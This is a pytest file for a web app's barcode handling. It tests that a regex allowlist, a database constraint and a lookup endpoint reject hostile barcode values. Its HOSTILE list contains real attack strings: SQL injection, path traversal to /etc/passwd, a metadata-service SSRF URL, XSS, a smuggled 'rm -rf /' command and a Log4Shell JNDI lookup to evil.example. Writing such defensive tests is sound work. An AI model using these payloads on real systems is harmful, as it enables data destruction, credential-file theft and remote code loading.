"""Barcodes as attacker-controlled input.

A barcode is not a number. Code128 and QR encode arbitrary bytes, anyone can
print one, and it arrives wearing the authority of a physical object — which is
exactly why it gets trusted when it should not be (T-43).

These payloads are the ones a printed label could plausibly carry. Since D-76 a part number may carry
letters, so the rule is an allowlist (4 to 40 of letters, digits and . _ -) and not "digits only", and
the point of these tests is that every payload below is still refused.
"""

from __future__ import annotations

import pytest

from conftest import login
from doom import validation as v
from doom.extensions import db
from doom.models import Item

HOSTILE = [
    "'; DROP TABLE items;--",
    '" OR "1"="1',
    "../../../etc/passwd",
    "..%2f..%2fetc%2fpasswd",
    "http://169.254.169.254/latest/meta-data/",
    "file:///etc/passwd",
    "<script>alert(1)</script>",
    "javascript:alert(1)",
    "0" * 200,
    "12345678\n90123456",
    "1234567; rm -rf /",
    "${jndi:ldap://evil.example/a}",
    "",
    "   ",
    "abc",                       # shorter than a part number can be
    "A" * 41,                    # longer than one can be
    "AB 1234",                   # a space
    "AB1234\n",                 # a trailing newline ($ would have let this through)
    "AB:1234", "AB/1234", "AB\\1234", "AB#1234", "AB?1234", "AB%1234", "AB'1234", 'AB"1234',
    "AB<1234>", "AB;1234", "AB=1234", "AB&1234", "AB\x001234", "ÅB-1234",
    "https://doom.example/t/#" + "A" * 43,        # one of our own QR labels
]

VALID = [
    "12345670", "036000291452", "4006381333931", "00012345600012",      # GTINs
    "AB-1234-C", "SKU_00042", "MFG.77.REV-B", "a1b2", "X" * 40,          # vendors' part numbers
]


class TestChokePoint:
    @pytest.mark.parametrize("payload", HOSTILE)
    def test_hostile_values_rejected(self, payload):
        assert not v.BARCODE_RE.match(payload)

    @pytest.mark.parametrize("code", VALID)
    def test_real_barcodes_and_part_numbers_accepted(self, code):
        assert v.BARCODE_RE.match(code)

    def test_only_a_gtin_is_ever_a_lookup_candidate(self):
        """What may leave this machine is narrower than what may be stored (T-40 to T-42)."""
        assert v.GTIN_RE.match("4006381333931") and not v.GTIN_RE.match("AB-1234-C")
        assert not v.GTIN_RE.match("1234567")

    def test_regex_is_anchored(self):
        """Unanchored, a payload could simply carry a valid code inside it."""
        assert not v.BARCODE_RE.match("12345670'; DROP TABLE items;--")
        assert not v.BARCODE_RE.match("evil\n12345670")


class TestStorageRejection:
    @pytest.mark.parametrize("payload", ["'; DROP TABLE items;--", "ab cd", "0" * 50, "a;b-1234"])
    def test_hostile_barcode_is_never_stored(self, client, alice, payload):
        """Rejected, not sanitised.

        A stored hostile value is only a delayed one — it would sit in the
        database waiting for some future code path to be less careful.
        """
        login(client, "alice")
        client.post("/items/new", data={
            "name": "Thing", "quantity": 1, "barcode": payload,
        }, follow_redirects=True)

        item = db.session.query(Item).filter_by(name="Thing").first()
        assert item is None or item.barcode is None

    def test_database_refuses_a_barcode_outside_the_allowlist(self, alice):
        """The CHECK constraint restates the rule where nothing can bypass it.

        Short enough to fit the column, so the CHECK is what rejects it rather than the column
        width: otherwise this would pass without the constraint existing at all.
        """
        from sqlalchemy.exc import IntegrityError

        db.session.add(Item(owner_id=alice.id, name="Direct", quantity=1, barcode="ab cd;ef"))
        with pytest.raises(IntegrityError):
            db.session.commit()
        db.session.rollback()

    def test_database_accepts_a_part_number(self, alice):
        db.session.add(Item(owner_id=alice.id, name="Direct3", quantity=1, barcode="AB-1234-C"))
        db.session.commit()
        assert db.session.query(Item).filter_by(name="Direct3").one().barcode == "AB-1234-C"

    def test_database_refuses_a_too_short_one(self, alice):
        from sqlalchemy.exc import IntegrityError

        db.session.add(Item(owner_id=alice.id, name="Direct4", quantity=1, barcode="abc"))
        with pytest.raises(IntegrityError):
            db.session.commit()
        db.session.rollback()

    def test_database_refuses_an_overlong_barcode(self, alice):
        """Two layers, two different errors, both refusals.

        A long payload is stopped by the column width before the CHECK is
        reached. Either way nothing hostile lands.
        """
        from sqlalchemy.exc import DataError, IntegrityError

        db.session.add(Item(owner_id=alice.id, name="Direct2", quantity=1,
                            barcode="'; DROP TABLE items;--"))
        with pytest.raises((DataError, IntegrityError)):
            db.session.commit()
        db.session.rollback()

    def test_a_part_number_round_trips(self, client, alice):
        login(client, "alice")
        client.post("/items/new", data={
            "name": "Hinge", "quantity": 1, "barcode": "MFG-77.REV_B",
        }, follow_redirects=True)
        assert db.session.query(Item).filter_by(name="Hinge").one().barcode == "MFG-77.REV_B"

    def test_valid_barcode_round_trips(self, client, alice):
        login(client, "alice")
        client.post("/items/new", data={
            "name": "Tinned beans", "quantity": 1, "barcode": "4006381333931",
        }, follow_redirects=True)

        item = db.session.query(Item).filter_by(name="Tinned beans").one()
        assert item.barcode == "4006381333931"


class TestLookupEndpoint:
    def test_hostile_barcode_is_a_400_not_a_lookup(self, client, alice):
        login(client, "alice")
        for payload in ("ab", "ab%20cd", "a%3Bb-1234", "x" * 41):
            assert client.get(f"/items/barcode/{payload}").status_code == 400, payload

    def test_a_part_number_is_matched_among_your_own_items_only(self, client, alice, app, monkeypatch):
        """A part number never goes to an outside lookup, even with a provider configured."""
        called = []
        monkeypatch.setattr("doom.blueprints.items.lookup_barcode", lambda *a, **k: called.append(a))
        monkeypatch.setitem(app.config, "BARCODE_LOOKUP_PROVIDER", "openfoodfacts")
        db.session.add(Item(owner_id=alice.id, name="Hinge", quantity=1, barcode="MFG-77.REV_B"))
        db.session.commit()
        login(client, "alice")

        mine = client.get("/items/barcode/MFG-77.REV_B").get_json()
        unknown = client.get("/items/barcode/ZZZ-99-UNKNOWN").get_json()

        assert mine["source"] == "local" and mine["name"] == "Hinge"
        assert unknown == {"source": "none"}
        assert called == []

    def test_local_match_returns_without_any_network_call(self, client, alice):
        """Local knowledge beats a third party, and leaks nothing."""
        db.session.add(Item(owner_id=alice.id, name="Known", quantity=1,
                            barcode="4006381333931"))
        db.session.commit()

        login(client, "alice")
        body = client.get("/items/barcode/4006381333931").get_json()
        assert body["source"] == "local"
        assert body["name"] == "Known"

    def test_lookup_is_off_by_default(self, client, alice):
        login(client, "alice")
        body = client.get("/items/barcode/12345670").get_json()
        assert body["source"] == "none"

    def test_another_users_barcode_is_not_a_local_match(self, client, alice, bob):
        """The lookup is ownership-scoped like everything else (T-44)."""
        db.session.add(Item(owner_id=bob.id, name="Bob's thing", quantity=1,
                            barcode="4006381333931"))
        db.session.commit()

        login(client, "alice")
        body = client.get("/items/barcode/4006381333931").get_json()
        assert body["source"] != "local"

    def test_requires_authentication(self, client):
        assert client.get("/items/barcode/12345670").status_code == 302
